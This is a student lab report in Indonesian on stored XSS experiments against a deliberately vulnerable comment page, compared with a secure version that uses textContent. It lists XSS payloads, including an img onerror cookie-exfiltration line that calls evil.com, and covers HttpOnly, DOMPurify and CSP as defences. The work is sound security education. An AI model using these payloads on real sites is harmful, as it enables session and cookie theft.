Nama : Chris Maruli Siagian
NIm : 2481004

**Eksperimen 1: Stored XSS Attack**
1.	Buka vulnerable.html
2.	Di form komentar, masukkan: 
o	Nama: Hacker
o	Komentar: <script>alert('XSS!')</script>
3.	Klik "Kirim Komentar"
4.	Catat: Apa yang terjadi?
Tidak terjadi apa apa. Palingan cuman ada nama pengirim komentarnya doang yakni HACKER Namun isi komentar nya tidak ada. 
 

**Eksperimen 2: Image Tag XSS**
1.	Masih di vulnerable.html
2.	Coba payload ini sebagai komentar: 
o	<img src="x" onerror="alert('XSS via img!')">
3.	Catat: Kenapa ini bekerja padahal tidak ada tag <script>? Hal ini dikarenakan saat browser melihat code <img src="x" onerror="alert('XSS via img!')"> ia menganggap bahwa ini adalah gambar dan bukan script. Saat browser gagal memuat gambar maka browser akan menjalankan code yang ada di dalam onerror. Disini, code yang ada di dalam onerror itu adalah “alert('XSS via img!')” jadi saat gambar gagal dimuat maka browser akan menjalankan code yang ada di dalam onerror tersebut dan akhirnya keluar deh alert yang bertuliskan “XSS via img”. Code ini : <img src="x" onerror="alert('XSS via img!')"> bisa berbahaya jika code di dalam onerrornya di isi dengan code berbahaya di karenakan browser yang menjalankan onerror saat gambarnya gagal dimuat dikarenakan onerror itu dianggap fitur normal HTML. Pada eksperiment sebelumnya kenapa scriptnya gagal dijalankan karena browser modern sekarang ini tidak akan menjalankan script karena <script> itu sangat berbahaya kalua disisipkan lewat innerHTML dikarenakan <script> itu akses penuh ke halaman web sehingga jika di dalam <script>….<script> dimasukkan kode berbahaya maka penyerang dapat mencuri data login, menyamar menjadi pengguna, mengubah tampilan website dan lain sebagainya. 
 

**Eksperimen 3: Cookie Stealing Simulation**
1.	Di vulnerable.html, masukkan komentar: 
o	<img src="x" onerror="alert('Cookie: ' + document.cookie)">
2.	Catat: Cookie apa yang muncul di alert? Cookie: sessionId=abc123xyz; username=JohnDoe
3.	Refleksi: Jika attacker mengganti alert() dengan fetch('<https://evil.com?cookie=>' + document.cookie), apa yang akan terjadi? Cookie: sessionId=abc123xyz; username=JohnDoe


**Eksperimen 4: DOM Manipulation**
1.	Coba payload ini: 
o	<img src="x" onerror="document.body.style.background='red'">
2.	Catat: Apa yang berubah di halaman? 
Hasilnya : Yang berubah adalah warna background yang awalnya berwarna putih berubah menjadi warna merah. 


**Eksperimen 5: Versi Secure**
1.	Buka secure.html
2.	Coba SEMUA payload dari Eksperimen 1-4
3.	Catat: Apa yang berbeda? Apakah XSS berhasil?
Hasil : saat melakukan eksperiment 1 sampai 4 pada secure.html yang berbeda adalah setiap code yang dikirimkan ke dalam komentar itu tidak mengubah apa apa dari tampilan website dan tidak ada alert dan lain sebagainya. Tampilan website masih sama seperti sebelumnya. Yang berbeda adalah setiap code yang dikirimkan dari eksperiment 1 sampai 4 itu semuanya tercatat di dalam list komentar beserta nama pengirimnya dan juga waktu pengiriman komentar tersebut. Apakah XSS berhasil ? TIDAK, XSS TIDAK BERHASIL MENJALANKAN AKSINYA. HOREEEEEEEEE
 

**Eksperimen 6: Bandingkan Kode**
Perhatikan perbedaan kode antara vulnerable dan secure:
// VULNERABLE
container.innerHTML = `<div>${userInput}</div>`;

// SECURE
const div = document.createElement('div');
div.textContent = userInput;
container.appendChild(div);
Pertanyaan: Jelaskan dengan kata-kata sendiri mengapa versi secure tidak vulnerable terhadap XSS.
Yang versi secure itu tidak vulnerable terhadap XSS dikarenakan adanya textcontent . Nah jadi saat kita menginput kode ini <script>alert('XSS')</script> maka <script> tersebut akan dianggap seperti teks biasa dan ditampilkan apa adanya serta tidak dieksekusi. Dengan begini walaupun berbagai macam kode berbahaya dikirimkan ke yang versi secure hasilnya tidak akan diinterpretasikan atau dieksekusi oleh browser melainkan hanya akan ditampilkan sebagai teks biasa saja seperti pada eksperiment ke 5 sehingga kode berbahaya tidak akan dapat dijalankan. 

Pertanyaan Refleksi
1.	Mengapa <img onerror> bisa menjalankan JavaScript?
Hal itu dikarenakan saat img yang biasanya hanya menampilkan gambar gagal ditampilkan maka javaScript yang ada di onerror akan dieksekusi. Jadi bisa dibilang onerror yang bisa disebut event handler dapat dieksploitasi untuk menjalankan JavaScript walaupun tidak ada <Script>
2.	Apa perbedaan antara Stored XSS dan Reflected XSS dari perspektif attacker?
Stored XSS itu adalah semacam input jahat yang disimpan di dalam server seperti database, komentar dan profill yang dimana input jahat tersebut akan dijalankan setiap ada yang buka halaman yang berisi input jahat tersebut. Contohnya itu kayak ada orang yang menyisipkan <Script> di komentar blog lalu orang orang yang buka komentar itu akan terkena alert dan akhirnya wasallam. 
Refleted XSS itu adalah semacam input jahat yang hanya dipantulkan langsung di halaman tanpa disimpan. Contohnya itu kayak ada orang yang mengirimkan URL lalu kalau ada pengguna yang klik link tersebut maka script tersebut akan langsung jalan dan akhirnya wassallam.
3.	Mengapa HttpOnly cookie penting dalam konteks XSS?
Hal itu dikarenakan HttpOnly cookie itu cookienya hanya dapat diakses oleh server dan tidak dapat diakses oleh javaScript. Nah browser akan mengirimkan cookie ke server secara otomatis saat adanya request namun attacker tidak bisa baca cookie tersebut lewat XSS. 
4.	Jika kamu perlu menampilkan rich text (dengan formatting), bagaimana caranya agar tetap aman?
Caranya adalah dengan menyaring atau men-‘sanitize’ input terlebih dahulu dengan menggunakan library seperti DOMPurify yang hanya mengizinkan tag aman dan menghapus <script> atau atribut berbahaya lainnya seperti onerror. Alternatif lain adalah menggunakan format non-HTML seperti Markdown, lalu merendernya menjadi HTML yang sudah disanitasi.
5.	Apa kegunaan Content Security Policy (CSP) header?
Content Security Policy (CSP) adalah header keamanan yang memberi tahu browser sumber mana saja yang diperbolehkan untuk memuat konten seperti script, style, image, atau frame. Dengan CSP, browser hanya menjalankan script dari sumber yang dipercaya, membatasi inline script atau eval, dan memblokir script dari server asing. Hal ini membuat serangan XSS lebih sulit, karena meskipun ada celah di kode, browser akan menolak mengeksekusi script berbahaya dari sumber yang tidak sah.
